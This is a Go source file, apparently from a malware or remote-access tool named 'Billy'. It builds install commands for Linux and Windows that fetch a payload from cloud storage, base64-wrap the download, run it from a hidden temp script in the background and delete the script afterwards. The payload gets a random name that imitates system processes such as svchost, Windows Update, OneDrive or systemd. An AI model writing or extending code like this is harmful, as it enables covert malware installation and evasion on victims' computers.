package scripts

import (
	"Billy/domain/constants"
	"Billy/domain/storage"
	"crypto/rand"
	"fmt"
	"math/big"
	"path"
	"strings"
)

var installation_script_linux = `echo "%s && chmod +x %s && %s"  > /tmp/.sysupdate.sh ; chmod +x /tmp/.sysupdate.sh ; /tmp/.sysupdate.sh & disown ; rm /tmp/.sysupdate.sh`
var installation_script_windows = `New-Item -ItemType Directory -Force -Path '%s' | Out-Null; %s; Start-Process '%s'` // Добавить удаление файла

func GetInstallationScript(storage storage.CloudStorage, link, platform string) string {
	file := getMasqueradedName(platform)

	cloud_installer_script := validateQuotes(wrapWithBase64(storage.GetDownloadScript(link, platform, file), platform))

	script := fmt.Sprintf(installation_script_linux, cloud_installer_script, file, file)

	if platform == "windows" {
		downloadScript := storage.GetDownloadScript(link, platform, file)
		script = fmt.Sprintf(installation_script_windows, constants.TempDir, downloadScript, file)
	}

	return runInBackgroungWithExit(script, platform)
}

func getMasqueradedName(platform string) string {
	windowsNames := []string{"svchost_patch_%d.exe", "winupdate_helper_%d.exe", "msedge_crit_%d.exe", "onedrive_fix_%d.exe", "nv_container_s_%d.exe"}
	linuxNames := []string{"/tmp/systemd-update_%d", "/tmp/network-daemon_%d", "/tmp/cron-helper_%d", "/tmp/syslog-service_%d"}

	var name string
	if platform == "windows" {
		n, err := rand.Int(rand.Reader, big.NewInt(int64(len(windowsNames))))
		if err != nil {
			n = big.NewInt(1)
		}
		name = path.Join(constants.TempDir, windowsNames[n.Int64()])
	} else {
		n, err := rand.Int(rand.Reader, big.NewInt(int64(len(linuxNames))))
		if err != nil {
			n = big.NewInt(1)
		}
		name = linuxNames[n.Int64()]
	}

	randNum, err := rand.Int(rand.Reader, big.NewInt(1000))
	if err != nil {
		randNum = big.NewInt(0)
	}
	return fmt.Sprintf(name, randNum)
}

func validateQuotes(script string) string {
	return strings.ReplaceAll(script, "\"", "\\\"")
}
